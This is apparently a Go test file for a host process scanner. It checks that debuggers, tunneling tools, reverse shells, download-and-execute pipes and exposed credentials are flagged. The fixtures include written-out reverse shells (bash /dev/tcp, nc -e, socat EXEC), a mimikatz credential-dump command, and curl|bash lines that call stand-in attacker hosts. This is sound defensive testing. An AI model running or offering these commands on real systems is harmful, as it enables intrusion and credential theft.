package scanners

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// withMockProcessesSnapshot injects synthetic process snapshot entries for testing.
func withMockProcessesSnapshot(t *testing.T, entries []ProcProcessEntry) {
	t.Helper()
	procSnapMu.Lock()
	origSnap := cachedSnapshot
	origTTL := snapshotTTL
	snapshotTTL = time.Hour
	byPID := make(map[int]*ProcProcessEntry, len(entries))
	for i := range entries {
		byPID[entries[i].PID] = &entries[i]
	}
	cachedSnapshot = &ProcSnapshot{
		CapturedAt: time.Now(),
		Processes:  entries,
		ByPID:      byPID,
		InodeMap:   make(map[string]socketProcessInfo),
	}
	procSnapMu.Unlock()
	t.Cleanup(func() {
		procSnapMu.Lock()
		cachedSnapshot = origSnap
		snapshotTTL = origTTL
		procSnapMu.Unlock()
	})
}

// withMockProcessesUserContext injects a deterministic UserContext for testing.
func withMockProcessesUserContext(t *testing.T, uid int) {
	t.Helper()
	InitUserContext()
	origCtx := cachedUserCtx
	cachedUserCtx = &UserContext{
		UID:      uid,
		GID:      uid,
		Username: "mockuser",
		GIDs:     map[int]bool{uid: true},
	}
	t.Cleanup(func() {
		cachedUserCtx = origCtx
	})
}

// withMockProcessesMaskSecrets overrides AuditCfg.MaskSecrets and restores it on cleanup.
func withMockProcessesMaskSecrets(t *testing.T, mask bool) {
	t.Helper()
	origMask := AuditCfg.MaskSecrets
	AuditCfg.MaskSecrets = mask
	t.Cleanup(func() {
		AuditCfg.MaskSecrets = origMask
	})
}

// TestProcesses executes characterization tests for scanners/processes.go (M11 Wave 2).
func TestProcesses(t *testing.T) {
	t.Run("T0.5.1_Positive_Debuggers", testProcessesPositiveDebuggers)
	t.Run("T0.5.1_Positive_ExploitTools", testProcessesPositiveExploitTools)
	t.Run("T0.5.1_Positive_ReverseShells", testProcessesPositiveReverseShells)
	t.Run("T0.5.1_Positive_RemotePipes", testProcessesPositiveRemotePipes)
	t.Run("T0.5.1_Positive_CmdlineSecrets", testProcessesPositiveCmdlineSecrets)
	t.Run("T0.5.1_Positive_NonLoginShells", testProcessesPositiveNonLoginShells)
	t.Run("T0.5.1_Positive_CombinedScan", testProcessesPositiveCombinedScan)
	t.Run("T0.5.2_NegativeBoundary", testProcessesNegativeBoundary)
	t.Run("T0.5.2_NegativeEnviron", testProcessesNegativeEnviron)
	t.Run("T0.5.3_EmptyMissing", testProcessesEmptyMissing)
	t.Run("T0.5.4_Malformed", testProcessesMalformed)
	t.Run("T0.5.5_LongLine", testProcessesLongLine)
	t.Run("T0.5.6_MaskSecrets", testProcessesMaskSecrets)
	t.Run("T0.5.7_HostInvariants", testProcessesHostInvariants)
	t.Run("T0.5.8_HostSmoke", testProcessesHostSmoke)
	t.Run("T0.5.9_UIDFilterMatrix", testProcessesUIDFilterMatrix)
	t.Run("T0.5.10_GoldenJSON", testProcessesGoldenJSON)
}

// testProcessesPositiveDebuggers validates debugger detection and netcat shadowing.
func testProcessesPositiveDebuggers(t *testing.T) {
	debuggers := []struct {
		cmd      string
		wantBase string
	}{
		{"gdb --pid 1234", "gdb"},
		{"/usr/bin/strace -p 4567", "strace"},
		{"ltrace -f ./binary", "ltrace"},
		{"lldb /opt/target", "lldb"},
		{"GDB -q", "GDB"},
		{"nc -l -p 4444 -e /bin/sh", "nc"},
		{"/bin/ncat -lvp 8080", "ncat"},
		{"netcat -e /bin/bash 10.0.0.1 4444", "netcat"},
	}

	for _, tc := range debuggers {
		danger, reason := checkProcessDanger(tc.cmd, 1000, nil)
		if !danger {
			t.Errorf("cmd %q expected dangerous, got false", tc.cmd)
		}
		wantReason := "Active debugger tool running: " + tc.wantBase
		if reason != wantReason {
			t.Errorf("cmd %q reason mismatch:\nwant: %s\ngot:  %s", tc.cmd, wantReason, reason)
		}
	}
}

// testProcessesPositiveExploitTools validates exploitation and tunneling tools.
func testProcessesPositiveExploitTools(t *testing.T) {
	tools := []struct {
		cmd      string
		wantBase string
	}{
		{"socat TCP-LISTEN:1337,fork EXEC:/bin/sh", "socat"},
		{"/usr/local/bin/chisel client 10.0.0.1:8000 R:80:127.0.0.1:80", "chisel"},
		{"ligolo-ng -connect 10.10.10.10:11601", "ligolo-ng"},
		{"/opt/mimikatz privilege::debug sekurlsa::logonpasswords exit", "mimikatz"},
		{"SOCAT tcp-listen:4444 stdout", "SOCAT"},
		{"CHISEL server --port 9000", "CHISEL"},
	}

	for _, tc := range tools {
		danger, reason := checkProcessDanger(tc.cmd, 1000, nil)
		if !danger {
			t.Errorf("cmd %q expected dangerous, got false", tc.cmd)
		}
		wantReason := "Suspicious exploitation/tunneling tool running: " + tc.wantBase
		if reason != wantReason {
			t.Errorf("cmd %q reason mismatch:\nwant: %s\ngot:  %s", tc.cmd, wantReason, reason)
		}
	}
}

// testProcessesPositiveReverseShells validates reverse shell and PTY allocation patterns.
func testProcessesPositiveReverseShells(t *testing.T) {
	cmds := []string{
		"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		"sh -i >& /dev/udp/192.168.1.100/53 0>&1",
		"python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
		"python -c 'import pty; pty.open()'",
		"/bin/bash -c \"cat < /dev/tcp/10.10.10.10/9001\"",
	}

	const wantReason = "Command line contains reverse shell socket or pty allocation patterns"
	for _, cmd := range cmds {
		danger, reason := checkProcessDanger(cmd, 1000, nil)
		if !danger {
			t.Errorf("cmd %q expected dangerous, got false", cmd)
		}
		if reason != wantReason {
			t.Errorf("cmd %q reason mismatch:\nwant: %s\ngot:  %s", cmd, wantReason, reason)
		}
	}
}

// testProcessesPositiveRemotePipes validates curl/wget piped directly into shell execution.
func testProcessesPositiveRemotePipes(t *testing.T) {
	cmds := []string{
		"curl http://evil.example.com/s.sh | bash",
		"curl -sSL https://raw.github.com/script | sh",
		"wget -qO- http://attacker.local/payload.sh | bash",
		"wget http://attacker.local/run | sh",
		"curl http://evil/script |bash",
		"wget -O- http://evil/script |sh",
	}

	const wantReason = "Command downloads and pipes directly into shell execution"
	for _, cmd := range cmds {
		danger, reason := checkProcessDanger(cmd, 1000, nil)
		if !danger {
			t.Errorf("cmd %q expected dangerous, got false", cmd)
		}
		if reason != wantReason {
			t.Errorf("cmd %q reason mismatch:\nwant: %s\ngot:  %s", cmd, wantReason, reason)
		}
	}
}

// testProcessesPositiveCmdlineSecrets validates detection of credential keywords in command lines.
func testProcessesPositiveCmdlineSecrets(t *testing.T) {
	cases := []struct {
		cmd     string
		wantKey string
	}{
		{"myapp --pass=SuperSecret1234", "pass="},
		{"mysql -u root --pwd=RootPass999 database", "pwd="},
		{"python app.py --secret=VaultMasterKey", "secret="},
		{"gh auth login --token=" + "ghp_" + "TokenSecret123", "token="},
		{"backend-service --api_key=" + "AIza" + "SyA12345678", "api_key="},
	}

	for _, tc := range cases {
		danger, reason := checkProcessDanger(tc.cmd, 1000, nil)
		if !danger {
			t.Errorf("cmd %q expected dangerous, got false", tc.cmd)
		}
		wantReason := "Command line exposes potential credential parameter (" + tc.wantKey + ")"
		if reason != wantReason {
			t.Errorf("cmd %q reason mismatch:\nwant: %s\ngot:  %s", tc.cmd, wantReason, reason)
		}
	}
}

// testProcessesPositiveNonLoginShells validates non-login system accounts running interactive shells.
func testProcessesPositiveNonLoginShells(t *testing.T) {
	userShells := map[int]string{
		33:    "/usr/sbin/nologin",
		65534: "/bin/false",
		105:   "/usr/bin/nologin",
	}

	cases := []struct {
		cmd      string
		uid      int
		wantBase string
	}{
		{"/bin/bash -i", 33, "bash"},
		{"/bin/sh", 65534, "sh"},
		{"dash", 105, "dash"},
		{"/usr/bin/zsh", 33, "zsh"},
		{"BASH -c 'id'", 65534, "BASH"},
	}

	for _, tc := range cases {
		danger, reason := checkProcessDanger(tc.cmd, tc.uid, userShells)
		if !danger {
			t.Errorf("cmd %q (uid %d) expected dangerous, got false", tc.cmd, tc.uid)
		}
		wantReason := "Non-login system service account (UID " + strings.TrimSpace(strings.Split(reason, ":")[0])
		if !strings.Contains(reason, "Non-login system service account") || !strings.Contains(reason, tc.wantBase) {
			t.Errorf("cmd %q (uid %d) unexpected reason: %s (wanted base %s)", tc.cmd, tc.uid, reason, tc.wantBase)
		}
		_ = wantReason
	}
}

// testProcessesPositiveCombinedScan validates ScanProcesses reason aggregation with cmdline and environ.
func testProcessesPositiveCombinedScan(t *testing.T) {
	withMockProcessesUserContext(t, 9999)
	withMockProcessesMaskSecrets(t, false)

	entries := []ProcProcessEntry{
		{
			PID:        2001,
			UID:        1001,
			Cmdline:    "/usr/local/bin/chisel client 10.0.0.1:8000",
			EnvironRaw: []byte("AWS_SECRET_ACCESS_KEY=" + "wJalrXUtnFEMI/" + "K7MDENG/bPxRfiCYEXAMPLEKEY\x00"),
		},
		{
			PID:        2002,
			UID:        1002,
			Cmdline:    "/usr/sbin/nginx -g 'daemon off;'",
			EnvironRaw: []byte("DATABASE_URL=postgres://user:pass@db:5432\x00JWT_TOKEN=sec12345\x00"),
		},
		{
			PID:        2003,
			UID:        1003,
			Cmdline:    "gdb --pid 999",
			EnvironRaw: []byte("PATH=/usr/bin:/bin\x00HOME=/root\x00"),
		},
	}
	withMockProcessesSnapshot(t, entries)

	results, err := ScanProcesses()
	if err != nil {
		t.Fatalf("ScanProcesses failed: %v", err)
	}
	if len(results) != 3 {
		t.Fatalf("expected 3 results, got %d", len(results))
	}

	wantCombined := "Suspicious exploitation/tunneling tool running: chisel | Exposed credentials in environ"
	if results[0].Reason != wantCombined || !results[0].IsDangerous || len(results[0].EnvSecrets) != 1 {
		t.Errorf("combined finding mismatch:\nreason: %s\ndanger: %v\nenv: %v", results[0].Reason, results[0].IsDangerous, results[0].EnvSecrets)
	}

	wantEnvOnly := "Exposed credentials detected in process environment variables"
	if results[1].Reason != wantEnvOnly || !results[1].IsDangerous || len(results[1].EnvSecrets) != 1 {
		t.Errorf("env-only finding mismatch:\nreason: %s\ndanger: %v\nenv: %v", results[1].Reason, results[1].IsDangerous, results[1].EnvSecrets)
	}

	wantCmdOnly := "Active debugger tool running: gdb"
	if results[2].Reason != wantCmdOnly || !results[2].IsDangerous || len(results[2].EnvSecrets) != 0 {
		t.Errorf("cmd-only finding mismatch:\nreason: %s\ndanger: %v\nenv: %v", results[2].Reason, results[2].IsDangerous, results[2].EnvSecrets)
	}
}

// testProcessesNegativeBoundary validates benign command lines, own UID, and display manager exclusions.
func testProcessesNegativeBoundary(t *testing.T) {
	withMockProcessesUserContext(t, 1000)
	withMockProcessesMaskSecrets(t, false)

	entries := []ProcProcessEntry{
		{PID: 101, UID: 1000, Cmdline: "gdb --pid 1"},
		{PID: 102, UID: 0, Cmdline: ""},
		{PID: 103, UID: 0, Cmdline: "/usr/sbin/sshd -D"},
	}
	withMockProcessesSnapshot(t, entries)

	results, err := ScanProcesses()
	if err != nil {
		t.Fatalf("ScanProcesses failed: %v", err)
	}
	if len(results) != 1 {
		t.Fatalf("expected 1 result (own UID and empty cmdline filtered), got %d", len(results))
	}
	if results[0].PID != 103 || results[0].IsDangerous {
		t.Errorf("expected PID 103 benign result, got %+v", results[0])
	}

	userShells := map[int]string{0: "/usr/sbin/nologin", 1000: "/bin/bash", 110: "/bin/false"}
	safeCases := []struct {
		cmd string
		uid int
	}{
		{"/bin/bash", 0},
		{"/bin/bash", 1000},
		{"/usr/bin/python3 script.py", 110},
		{"/usr/bin/curl https://example.com/archive.tar.gz", 1000},
		{"/bin/sh /usr/lib/lightdm/lightdm-greeter-session", 110},
		{"sh /usr/libexec/gdm-session-worker", 110},
		{"/bin/bash /usr/lib/sddm/sddm-helper", 110},
	}
	for _, tc := range safeCases {
		danger, reason := checkProcessDanger(tc.cmd, tc.uid, userShells)
		if danger || reason != "" {
			t.Errorf("safe cmd %q (uid %d) flagged: danger=%v, reason=%s", tc.cmd, tc.uid, danger, reason)
		}
	}
}

// testProcessesNegativeEnviron validates parseEnviron noise rejection and benign environment variables.
func testProcessesNegativeEnviron(t *testing.T) {
	withMockProcessesMaskSecrets(t, false)

	noise := []byte(
		"PATH=/usr/bin:/bin\x00" +
			"HOME=/root\x00" +
			"USER=nobody\x00" +
			"API_KEY=placeholder\x00" +
			"PASSWORD=changeme\x00" +
			"TOKEN=123\x00" +
			"SECRET=xxxxxx123\x00" +
			"AUTH_TOKEN=generic\x00" +
			"JWT_TOKEN=dummy\x00" +
			"PASSWD=none\x00" +
			"DB_PASS=null\x00",
	)

	findings := parseEnviron(noise)
	if len(findings) != 0 {
		t.Fatalf("expected 0 findings for noise and non-sensitive vars, got %d: %v", len(findings), findings)
	}
}

// testProcessesEmptyMissing verifies empty snapshots, whitespace-only cmdlines, and nil environ handling.
func testProcessesEmptyMissing(t *testing.T) {
	withMockProcessesUserContext(t, 1000)
	withMockProcessesSnapshot(t, []ProcProcessEntry{})

	results, err := ScanProcesses()
	if err != nil {
		t.Fatalf("expected nil err on empty snapshot, got %v", err)
	}
	if len(results) != 0 {
		t.Fatalf("expected empty results slice, got %d items", len(results))
	}

	for _, blank := range []string{"", "   ", "\t\t\n  "} {
		danger, reason := checkProcessDanger(blank, 1000, nil)
		if danger || reason != "" {
			t.Errorf("blank cmdline %q returned danger=%v reason=%q", blank, danger, reason)
		}
	}

	if res := parseEnviron(nil); res != nil {
		t.Errorf("parseEnviron(nil) expected nil, got %v", res)
	}
	if res := parseEnviron([]byte{}); res != nil {
		t.Errorf("parseEnviron([]byte{}) expected nil, got %v", res)
	}
}

// testProcessesMalformed validates malformed environ streams, maskSecretValue edge cases, and username lookups.
func testProcessesMalformed(t *testing.T) {
	malformed := []byte(
		"\x00\x00" +
			"ENTRY_WITHOUT_EQUALS\x00" +
			"JWT_TOKEN=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9=abc\x00" +
			"  PASSWORD  =  secret12345  \x00" +
			"EMPTY_VALUE_KEY=\x00",
	)

	withMockProcessesMaskSecrets(t, false)
	findings := parseEnviron(malformed)
	if len(findings) != 2 {
		t.Fatalf("expected 2 valid parsed findings from malformed stream, got %d: %v", len(findings), findings)
	}

	maskCases := []struct {
		in   string
		want string
	}{
		{"", "****"},
		{"a", "****"},
		{"abcd", "****"},
		{"abcde", "abcd********"},
		{"secret_val_1234", "secr********"},
	}
	for _, mc := range maskCases {
		if got := maskSecretValue(mc.in); got != mc.want {
			t.Errorf("maskSecretValue(%q) mismatch: want %q, got %q", mc.in, mc.want, got)
		}
	}

	if name := lookupUsername(0); name != "root" {
		t.Errorf("lookupUsername(0) expected 'root', got %q", name)
	}
	if name := lookupUsername(999888777); name != "unknown" {
		t.Errorf("lookupUsername(999888777) expected 'unknown', got %q", name)
	}
}

// testProcessesLongLine verifies > 64 KiB cmdline and environ streams without truncation or loss.
func testProcessesLongLine(t *testing.T) {
	withMockProcessesUserContext(t, 9999)
	withMockProcessesMaskSecrets(t, false)

	longPrefix := strings.Repeat("A", 70000)
	longCmd := "/usr/bin/custom-worker --data=" + longPrefix + " --token=supersecret123"

	danger, reason := checkProcessDanger(longCmd, 1000, nil)
	if !danger || !strings.Contains(reason, "token=") {
		t.Fatalf("failed detecting token in > 64 KiB cmdline: danger=%v reason=%s", danger, reason)
	}

	longBenign := strings.Repeat("X", 70000)
	longRaw := []byte("BIG_CONFIG=" + longBenign + "\x00AWS_SECRET_ACCESS_KEY=" + "wJalrXUtnFEMI/" + "K7MDENG/bPxRfiCYEXAMPLEKEY\x00")
	findings := parseEnviron(longRaw)
	if len(findings) != 1 {
		t.Fatalf("expected 1 finding in > 64 KiB environ stream, got %d", len(findings))
	}
	if !strings.HasPrefix(findings[0], "AWS_SECRET_ACCESS_KEY=") {
		t.Errorf("unexpected finding in long environ: %s", findings[0])
	}
}

// testProcessesMaskSecrets validates cleartext vs masked secret reporting.
func testProcessesMaskSecrets(t *testing.T) {
	withMockProcessesUserContext(t, 9999)
	envPayload := []byte("API_KEY=topsecretvalue123\x00")

	withMockProcessesMaskSecrets(t, false)
	unmasked := parseEnviron(envPayload)
	if len(unmasked) != 1 || unmasked[0] != "API_KEY=topsecretvalue123" {
		t.Fatalf("expected cleartext secret, got %v", unmasked)
	}

	withMockProcessesSnapshot(t, []ProcProcessEntry{
		{PID: 301, UID: 1000, Cmdline: "/usr/bin/app", EnvironRaw: envPayload},
	})
	resUnmasked, err := ScanProcesses()
	if err != nil || len(resUnmasked) != 1 || resUnmasked[0].EnvSecrets[0] != "API_KEY=topsecretvalue123" {
		t.Fatalf("unmasked ScanProcesses failed: err=%v, res=%+v", err, resUnmasked)
	}

	withMockProcessesMaskSecrets(t, true)
	masked := parseEnviron(envPayload)
	if len(masked) != 1 || masked[0] != "API_KEY=tops********" {
		t.Fatalf("expected masked secret 'API_KEY=tops********', got %v", masked)
	}

	resMasked, err := ScanProcesses()
	if err != nil || len(resMasked) != 1 || resMasked[0].EnvSecrets[0] != "API_KEY=tops********" {
		t.Fatalf("masked ScanProcesses failed: err=%v, res=%+v", err, resMasked)
	}
}

// testProcessesHostInvariants verifies /etc/passwd parsing and ScanPtraceScope kernel query invariants.
func testProcessesHostInvariants(t *testing.T) {
	shells := getSystemUserShells()
	rootShell, ok := shells[0]
	if !ok || rootShell == "" {
		t.Errorf("expected root (UID 0) to have non-empty shell in /etc/passwd, got ok=%v, shell=%q", ok, rootShell)
	}

	ptraceRes, err := ScanPtraceScope()
	if err != nil {
		t.Fatalf("ScanPtraceScope returned unexpected error: %v", err)
	}
	if ptraceRes == nil {
		t.Fatal("ScanPtraceScope returned nil result")
	}
	if ptraceRes.Scope < 0 || ptraceRes.Scope > 3 {
		t.Errorf("unexpected ptrace scope value: %d", ptraceRes.Scope)
	}
	if ptraceRes.IsDangerous != (ptraceRes.Scope == 0) {
		t.Errorf("expected IsDangerous == (Scope == 0), got IsDangerous=%v, Scope=%d", ptraceRes.IsDangerous, ptraceRes.Scope)
	}
	if ptraceRes.Reason == "" {
		t.Errorf("expected non-empty Reason for ptrace scope %d", ptraceRes.Scope)
	}
}

// testProcessesHostSmoke verifies live host execution of ScanProcesses without panics or leaks.
func testProcessesHostSmoke(t *testing.T) {
	withMockProcessesMaskSecrets(t, false)
	InvalidateProcSnapshot()

	results, err := ScanProcesses()
	if err != nil {
		t.Logf("host ScanProcesses returned error (expected in restricted containers): %v", err)
		return
	}

	currentUID := GetUserContext().UID
	for _, p := range results {
		if p.UID == currentUID {
			t.Errorf("process list leaked own UID %d: PID %d (%s)", currentUID, p.PID, p.Command)
		}
		if p.Command == "" {
			t.Errorf("process list contained empty Command: PID %d", p.PID)
		}
		if p.PID <= 0 {
			t.Errorf("invalid PID: %d", p.PID)
		}
		if p.User == "" {
			t.Errorf("empty User field for PID %d", p.PID)
		}
	}
}

// testProcessesUIDFilterMatrix verifies UserContext UID filtering across multiple simulated UIDs.
func testProcessesUIDFilterMatrix(t *testing.T) {
	entries := []ProcProcessEntry{
		{PID: 501, UID: 0, Cmdline: "/usr/sbin/sshd -D"},
		{PID: 502, UID: 1000, Cmdline: "worker-process"},
		{PID: 503, UID: 65534, Cmdline: "nobody-daemon"},
	}
	withMockProcessesSnapshot(t, entries)

	cases := []struct {
		userUID  int
		wantPIDs []int
	}{
		{0, []int{502, 503}},
		{1000, []int{501, 503}},
		{65534, []int{501, 502}},
		{9999, []int{501, 502, 503}},
	}

	for _, tc := range cases {
		withMockProcessesUserContext(t, tc.userUID)
		res, err := ScanProcesses()
		if err != nil {
			t.Fatalf("ScanProcesses failed for user UID %d: %v", tc.userUID, err)
		}
		if len(res) != len(tc.wantPIDs) {
			t.Fatalf("user UID %d expected %d results, got %d", tc.userUID, len(tc.wantPIDs), len(res))
		}
		for i, wantPID := range tc.wantPIDs {
			if res[i].PID != wantPID {
				t.Errorf("user UID %d index %d expected PID %d, got %d", tc.userUID, i, wantPID, res[i].PID)
			}
		}
	}
}

// buildGoldenProcessesEntries constructs the deterministic scenario entries for golden snapshot pinning.
func buildGoldenProcessesEntries() []ProcProcessEntry {
	return []ProcProcessEntry{
		{
			PID:     1001,
			UID:     999001,
			Cmdline: "gdb --pid 1234",
		},
		{
			PID:     1002,
			UID:     999002,
			Cmdline: "socat TCP-LISTEN:1337 EXEC:/bin/sh",
		},
		{
			PID:     1003,
			UID:     999003,
			Cmdline: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		},
		{
			PID:     1004,
			UID:     999004,
			Cmdline: "curl -sSL http://evil.local/s.sh | bash",
		},
		{
			PID:     1005,
			UID:     999005,
			Cmdline: "python worker.py --token=secrettoken123",
		},
		{
			PID:        1006,
			UID:        999006,
			Cmdline:    "/usr/bin/app-runner",
			EnvironRaw: []byte("AWS_SECRET_ACCESS_KEY=" + "wJalrXUtnFEMI/" + "K7MDENG/bPxRfiCYEXAMPLEKEY\x00"),
		},
		{
			PID:        1007,
			UID:        999007,
			Cmdline:    "/usr/local/bin/chisel server --port 8000",
			EnvironRaw: []byte("JWT_TOKEN=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.e30.t-IDcSemACt8x4iTMCda8Yhe3iZaWbvV5XKSTbuAn0M\x00"),
		},
		{
			PID:     1008,
			UID:     0,
			Cmdline: "/usr/sbin/sshd -D",
		},
	}
}

// testProcessesGoldenJSON validates serialized results against char_processes.json (T0.5.10).
func testProcessesGoldenJSON(t *testing.T) {
	withMockProcessesUserContext(t, 999999)
	withMockProcessesMaskSecrets(t, false)
	withMockProcessesSnapshot(t, buildGoldenProcessesEntries())

	records, err := ScanProcesses()
	if err != nil {
		t.Fatalf("failed scanning processes for golden: %v", err)
	}

	buf := &bytes.Buffer{}
	enc := json.NewEncoder(buf)
	enc.SetEscapeHTML(false)
	enc.SetIndent("", "  ")
	if err := enc.Encode(records); err != nil {
		t.Fatalf("failed to encode golden records: %v", err)
	}

	goldenPath := filepath.Join("testdata", "char_processes.json")
	wantBytes, err := os.ReadFile(goldenPath)
	if err != nil {
		t.Fatalf("failed to read golden file %s: %v", goldenPath, err)
	}

	gotStr := strings.TrimSpace(buf.String())
	wantStr := strings.TrimSpace(string(wantBytes))
	if gotStr != wantStr {
		t.Fatalf("golden mismatch for %s:\n--- GOT ---\n%s\n--- WANT ---\n%s", goldenPath, gotStr, wantStr)
	}
}
